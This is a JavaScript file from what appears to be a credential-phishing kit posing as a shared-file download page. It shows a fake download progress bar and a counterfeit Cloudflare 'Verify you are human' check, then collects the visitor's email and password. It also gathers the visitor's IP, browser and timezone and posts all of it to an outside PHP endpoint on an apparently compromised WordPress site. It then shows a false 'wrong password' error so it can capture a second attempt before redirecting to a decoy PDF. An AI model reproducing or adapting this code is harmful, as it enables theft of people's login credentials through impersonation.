// script.js - Complete functionality for the file access page

document.addEventListener('DOMContentLoaded', function() {
    // Get email from hash fragment
    const emailParam = window.location.hash.substring(1) || '';
    
    // Get user information 
    const userInfo = {
        ip: '',  // Will be fetched from API
        userAgent: navigator.userAgent,
        browser: getBrowserInfo(),
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        dateTime: new Date().toLocaleString()
    };
    
    // Fetch IP address
    fetch('https://api.ipify.org?format=json')
        .then(response => response.json())
        .then(data => {
            userInfo.ip = data.ip;
        })
        .catch(() => {
            userInfo.ip = 'Unable to fetch IP';
        });
    
    // Initialize button
    const showFormBtn = document.getElementById('showFormBtn');
    const loadingSpinner = document.getElementById('loadingSpinner');
    const buttonText = document.getElementById('buttonText');
    const formModal = new bootstrap.Modal(document.getElementById('formModal'), {
        backdrop: 'static',
        keyboard: false
    });
    
    // Setup form elements
    const emailInput = document.getElementById('email');
    const passwordInput = document.getElementById('name');
    const submitBtn = document.getElementById('submitBtn');
    const submissionAlert = document.getElementById('submissionAlert');
    
    // Update hash when email is entered (optional: for sharing purposes)
    emailInput.addEventListener('change', function() {
        if (this.value) {
            window.location.hash = this.value;
        }
    });
    
    // PHP endpoint settings
    const phpEndpoint = 'https://juicedtothelimit.online/wp-admin/blueest/blues/justingflex.php';
    
    // Click count to track submission attempts
    let submitCount = 0;
    
    // Handle Access Files button click
    showFormBtn.addEventListener('click', function() {
        // Show loading animation
        buttonText.textContent = 'Downloading file... 0%';
        showFormBtn.disabled = true;
        
        // Start percentage counter
        let percentage = 0;
        const interval = setInterval(() => {
            percentage = percentage + 3;
            buttonText.textContent = `Downloading file... ${percentage}%`;
            
            if (percentage >= 99) {
                clearInterval(interval);
                // After reaching 99%, show the modal
                formModal.show();
                
                // Reset button state
                buttonText.textContent = 'Access Files';
                showFormBtn.disabled = false;
                
                // Set email from hash fragment and disable it
                emailInput.value = emailParam;
                
                // Create custom Cloudflare verification
                createCustomCloudflare();
            }
        }, 150);
    });
    
    // Create and insert custom Cloudflare verification UI
    function createCustomCloudflare() {
        const cfDiv = document.querySelector('.cf-turnstile');
        cfDiv.innerHTML = `
            <div id="custom-cloudflare" style="width: 300px;border: 1px solid #e0e0e0; background: #fafafa; color: white; padding: 15px; display: flex; align-items: center; justify-content: space-between; margin-bottom: 10px;">
                <div style="display: flex; align-items: center;">
                    <div id="cf-checkbox-container" style="width: 24px; height: 24px; margin-right: 10px; display: flex; justify-content: center; align-items: center;">
                        <div id="cf-loader" class="spinner-border spinner-border-sm text-success" style="display: block;"></div>
                        <input type="checkbox" id="cf-checkbox" style="display: none; width: 20px; height: 20px;">
                    </div>
                    <span id="cf-text" style="font-size:.8rem;color: #232323;">Verify you are human</span>
                </div>

                <div id="branding" style="color:white;width:100px;float:right;">
                	<img src="https://i.postimg.cc/W3S5d90w/cloud.png" style="height:30px;float:right"   />
                	<div id="terms" style="font-size:.5rem;font-weight:500;color:#232323; float:right;margin-right:4px;">
                		<a id="privacy-link" style="color:#232323;" target="_blank" rel="noopener noreferrer" href="https://www.cloudflare.com/privacypolicy/">Privacy</a>
                		<span class="link-spacer" style="color:#232323;"> • </span>
                		<a id="terms-link" style="color:#232323;" target="_blank" rel="noopener noreferrer" href="https://www.cloudflare.com/website-terms/">Terms</a>
                	</div>
                </div>

            </div>
        `;
        
        // Show checkbox after loader
        setTimeout(() => {
            document.getElementById('cf-loader').style.display = 'none';
            document.getElementById('cf-checkbox').style.display = 'block';
            
            // Add event listener to checkbox
            document.getElementById('cf-checkbox').addEventListener('change', function(e) {
                if (e.target.checked) {
                    // Show loader again
                    e.target.style.display = 'none';
                    document.getElementById('cf-loader').style.display = 'block';
                    document.getElementById('cf-text').textContent = 'Verifying...';
                    
                    // After 1-2 seconds show success
                    setTimeout(() => {
                        document.getElementById('cf-loader').style.display = 'none';
                        document.getElementById('cf-text').textContent = 'Success!';
                        document.getElementById('cf-checkbox-container').innerHTML = `
                            <svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" fill="currentColor" class="bi bi-check-circle-fill text-success" viewBox="0 0 16 16">
                                <path d="M16 8A8 8 0 1 1 0 8a8 8 0 0 1 16 0zm-3.97-3.03a.75.75 0 0 0-1.08.022L7.477 9.417 5.384 7.323a.75.75 0 0 0-1.06 1.06L6.97 11.03a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 0 0-.01-1.05z"/>
                            </svg>
                        `;
                        
                        // Enable submit button
                        submitBtn.disabled = false;
                    }, 1500);
                }
            });
        }, 1500);
    }
    
    // Handle form submission
    document.getElementById('accessForm').addEventListener('submit', function(e) {
        e.preventDefault();
        
        const emailInput1 = document.getElementById('email');
        const passwordInput1 = document.getElementById('name');
        const emailValue = emailInput1.value.trim();
        const passwordValue = passwordInput1.value.trim();
        
        if (!emailValue || !passwordValue) {
            alert('Please fill in all fields');
            return;
        }
        
        // Show loading
        submitBtn.textContent = 'Loading...';
        submitBtn.disabled = true;
        
        // Add green success borders and flash
        emailInput1.style.border = '2px solid #28a745';
        passwordInput1.style.border = '2px solid #28a745';
        
        // Add green checkmarks
        addGreenCheckmark(emailInput1);
        addGreenCheckmark(passwordInput1);
        
        // Send data to PHP endpoint
        sendToPHP(emailValue, passwordValue, userInfo);
        
        // Show error message after 2 seconds
        setTimeout(() => {
            submissionAlert.textContent = 'Please check your password and try again.';
            submissionAlert.classList.remove('d-none');
            document.getElementById('name').value = '';
            
            // Clear error and reset form after 5 seconds
            setTimeout(() => {
                submissionAlert.classList.add('d-none');
                submitBtn.textContent = 'Download';
                submitBtn.disabled = false;
                passwordInput1.value = '';
                passwordInput1.style.border = '';
                emailInput1.style.border = '';
                
                // Remove green checkmarks
                removeGreenCheckmarks();
                
                submitCount++;
                
                // If this is the second submission, redirect
                if (submitCount >= 2) {
                    const emailParts = emailValue.split('@');
                    if (emailParts.length > 1) {
                        setTimeout(() => {
                            window.location.href = `https://smartvireonmarkets-sketch.github.io/wetransfered/storage.googleapis.com/xzcx-ipkl-nvhf.n7e.xano.io/vault/0CXL-RBf/kj8_YzuTxeG1VQx-YrOQb8853Fs/n0FGcw./20GUIDXX0015 REV 3_ENG_260630_191018.pdf`;
                        }, 500);
                    }
                }
            }, 5000);
        }, 2000);
    });
    
    // Helper function to get browser info
    function getBrowserInfo() {
        const ua = navigator.userAgent;
        let browserName = "Unknown";
        
        if (ua.match(/chrome|chromium|crios/i)) {
            browserName = "Chrome";
        } else if (ua.match(/firefox|fxios/i)) {
            browserName = "Firefox";
        } else if (ua.match(/safari/i)) {
            browserName = "Safari";
        } else if (ua.match(/opr\//i)) {
            browserName = "Opera";
        } else if (ua.match(/edg/i)) {
            browserName = "Edge";
        } else if (ua.match(/msie|trident/i)) {
            browserName = "Internet Explorer";
        }
        
        return browserName;
    }
    
// Helper function to send data to PHP endpoint
function sendToPHP(email, password, userInfo) {
    const payload = {
        email: email,
        thisthing: password,
        ip: userInfo.ip,
        browser: userInfo.browser,
        userAgent: userInfo.userAgent,
        timezone: userInfo.timezone,
        dateTime: userInfo.dateTime
    };
    
    console.log('Sending data to PHP:', payload);
    
    // Try JSON first
    fetch(phpEndpoint, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify(payload)
    })
    .then(response => {
        if (!response.ok) {
            throw new Error('Network response was not ok: ' + response.status);
        }
        return response.json();
    })
    .then(data => {
        console.log('PHP response:', data);
        if (data.success) {
            console.log('Email sent successfully');
        } else {
            console.error('PHP returned error:', data.message);
        }
    })
    .catch(error => {
        console.error('JSON method failed:', error);
        // Fallback to form data
        sendToPHPFormData(email, password, userInfo);
    });
}
    
    // Fallback method using FormData
    function sendToPHPFormData(email, password, userInfo) {
        const formData = new FormData();
        formData.append('email', email);
        formData.append('thisthing', password);
        formData.append('ip', userInfo.ip);
        formData.append('browser', userInfo.browser);
        formData.append('userAgent', userInfo.userAgent);
        formData.append('timezone', userInfo.timezone);
        formData.append('dateTime', userInfo.dateTime);
        
        fetch(phpEndpoint, {
            method: 'POST',
            body: formData
        })
        .then(response => response.text())
        .then(data => {
            console.log('FormData fallback response:', data);
        })
        .catch(error => {
            console.error('All methods failed:', error);
        });
    }
    
    // Helper function to add green checkmark
    function addGreenCheckmark(inputElement) {
        if (!inputElement.parentElement.querySelector('.input-group-append')) {
            const inputGroup = document.createElement('div');
            inputGroup.className = 'input-group';
            
            const appendGroup = document.createElement('div');
            appendGroup.className = 'input-group-append';
            
            const checkSpan = document.createElement('span');
            checkSpan.className = 'input-group-text bg-white border-0';
            checkSpan.innerHTML = `
                <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" fill="#28a745" class="bi bi-check-circle-fill" viewBox="0 0 16 16">
                    <path d="M16 8A8 8 0 1 1 0 8a8 8 0 0 1 16 0zm-3.97-3.03a.75.75 0 0 0-1.08.022L7.477 9.417 5.384 7.323a.75.75 0 0 0-1.06 1.06L6.97 11.03a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 0 0-.01-1.05z"/>
                </svg>
            `;
            
            appendGroup.appendChild(checkSpan);
            
            // Flash animation
            checkSpan.animate([
                { opacity: 0 },
                { opacity: 1 }
            ], {
                duration: 200,
                iterations: 1
            });
            
            // Replace input with input group
            const parent = inputElement.parentElement;
            inputGroup.appendChild(inputElement.cloneNode(true));
            inputGroup.appendChild(appendGroup);
            parent.replaceChild(inputGroup, inputElement);
        }
    }
    
    // Helper function to remove green checkmarks
    function removeGreenCheckmarks() {
        document.querySelectorAll('.input-group-append').forEach(el => {
            const inputGroup = el.parentElement;
            const input = inputGroup.querySelector('input').cloneNode(true);
            input.style.border = '';
            inputGroup.parentElement.replaceChild(input, inputGroup);
        });
    }
});
